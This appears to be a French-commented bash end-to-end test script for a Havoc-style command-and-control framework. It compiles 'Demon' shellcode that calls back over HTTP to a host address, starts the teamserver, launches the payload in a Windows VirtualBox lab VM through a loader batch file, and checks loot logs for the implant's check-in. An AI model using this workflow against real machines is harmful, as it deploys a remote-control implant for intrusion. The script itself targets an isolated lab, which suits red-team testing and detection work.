#!/usr/bin/env bash
# E2E: build Demon shellcode (HTTP -> 10.0.2.2), teamserver lab profile, testloader dans Xayah-Win11-Lab.
set -euo pipefail
REPO="$(cd "$(dirname "$0")/.." && pwd)"
VM_NAME="${VM_NAME:-Xayah-Win11-Lab}"
WIN_USER="${WIN_USER:-User}"
WIN_PASS="${WIN_PASS:-XayahLab!123}"
HTTP_PORT="${MUGEN_LAB_HTTP_PORT:-18080}"
TS_PORT="${MUGEN_LAB_TS_PORT:-40057}"
SHARE="${MUGEN_VM_SHARE:-$HOME/koshmare/Xayah/agent/Bin}"
PROFILE="$REPO/profiles/mugen-win-lab.yaotl"
OUT_BIN="$SHARE/MugenDemon.x64.bin"
LOG="${MUGEN_LAB_LOG:-/tmp/mugen-demon-lab.log}"
MARKER="${SHARE}/mugen-demon-e2e.ok"

mkdir -p "$SHARE"
rm -f "$MARKER"

if ! grep -q "Port = $TS_PORT" "$PROFILE" 2>/dev/null; then
  echo "[!] Profil $PROFILE: vérifie Port teamserver ($TS_PORT) et listener $HTTP_PORT" >&2
fi

echo "[*] Compilation Demon shellcode..."
cd "$REPO/teamserver"
MUGEN_LAB_BUILD=1 MUGEN_SHELLCODE_OUT="$OUT_BIN" MUGEN_LAB_HTTP_PORT="$HTTP_PORT" \
  go test ./pkg/common/builder/ -run TestDemonShellcodeLabBuild -timeout 25m -count=1
ls -la "$OUT_BIN"

# testloader (Xayah lab ou repo)
TL="$HOME/koshmare/Xayah/tools/testloader/Bin/testloader.exe"
if [[ ! -f "$TL" ]]; then
  echo "[!] testloader absent: $TL" >&2
  exit 1
fi
cp -f "$TL" "$SHARE/testloader.exe"

if ss -tlnp 2>/dev/null | grep -q ":$HTTP_PORT "; then
  echo "[*] Port $HTTP_PORT déjà utilisé — suppose teamserver actif."
else
  echo "[*] Démarrage teamserver (profil lab)..."
  if pgrep -f "mugen.*server.*mugen-win-lab" >/dev/null 2>&1; then
    echo "[*] Instance mugen-win-lab déjà lancée."
  else
    cd "$REPO"
    : >"$LOG"
    nohup ./mugen server --profile "$PROFILE" >>"$LOG" 2>&1 &
    echo $! > /tmp/mugen-demon-lab.pid
    for i in $(seq 1 30); do
      if ss -tlnp 2>/dev/null | grep -q ":$HTTP_PORT "; then
        echo "[+] Listener HTTP :$HTTP_PORT"
        break
      fi
      sleep 2
    done
  fi
fi

STATE=$(VBoxManage showvminfo "$VM_NAME" --machinereadable 2>/dev/null | awk -F'"' '/VMState=/{print $2}')
if [[ "${STATE:-}" != "running" ]]; then
  VBoxManage startvm "$VM_NAME" --type headless
fi

BAT="$SHARE/run-mugen-demon-lab.bat"
{
  echo '@echo off'
  echo "net user ${WIN_USER} ${WIN_PASS}"
  echo 'net use X: \\vboxsvr\xayah /persistent:no'
  echo 'if errorlevel 1 (echo SHARE_FAIL & exit /b 1)'
  echo 'start /B X:\testloader.exe X:\MugenDemon.x64.bin'
  echo 'echo E2E_LAUNCHED> C:\Users\Public\mugen-demon-e2e.txt'
} >"$BAT"

VBoxManage sharedfolder add "$VM_NAME" --name xayah --hostpath "$SHARE" --automount --transient 2>/dev/null || true

run_gc() {
  VBoxManage guestcontrol "$VM_NAME" run \
    --username "$WIN_USER" --password "$WIN_PASS" \
    --exe "C:\\Windows\\System32\\cmd.exe" \
    --timeout 120000 --no-wait-stdout --no-wait-stderr \
    --ignore-orphaned-processes \
    -- cmd.exe /c "$1"
}

CMD='net use X: \\\\vboxsvr\\xayah && X:\\run-mugen-demon-lab.bat'
echo "[*] Lancement shellcode dans la VM..."
if ! run_gc "$CMD" 2>/dev/null; then
  echo "[!] guestcontrol échoué — exécute run-mugen-demon-lab.bat manuellement (partage xayah)."
fi

echo "[*] Attente check-in Demon (90s)..."
sleep 90

LOOT_LOG="$REPO/data/loot/teamserver.log"
if [[ -f "$LOOT_LOG" ]] && grep -qiE 'registered a new agent|DEMON|demon' "$LOOT_LOG" 2>/dev/null; then
  echo "[+] Indices check-in dans $LOOT_LOG:"
  grep -iE 'registered a new agent|Hostname|lab-http' "$LOOT_LOG" | tail -20 || true
  echo OK >"$MARKER"
  exit 0
fi

if [[ -f "$LOG" ]] && grep -qiE 'registered a new agent|New demon|check-in' "$LOG" 2>/dev/null; then
  echo "[+] Indices check-in dans $LOG:"
  grep -iE 'New demon|registered|Agent|Demon|session' "$LOG" | tail -20 || true
  date -Iseconds >"$MARKER"
  echo OK >"$MARKER"
  echo "[+] E2E probablement OK — voir client Mugen ou $LOG"
  exit 0
fi

if sqlite3 "$REPO/data/teamserver.db" "SELECT name FROM sqlite_master WHERE type='table';" 2>/dev/null | grep -qi agent; then
  N=$(sqlite3 "$REPO/data/teamserver.db" "SELECT COUNT(*) FROM agents;" 2>/dev/null || echo 0)
  if [[ "${N:-0}" -gt 0 ]]; then
    echo "[+] agents en base: $N"
    echo OK >"$MARKER"
    exit 0
  fi
fi

echo "[!] Pas de preuve automatique de check-in. Vérifie $LOG et la VM (processus testloader)." >&2
tail -40 "$LOG" 2>/dev/null || true
exit 1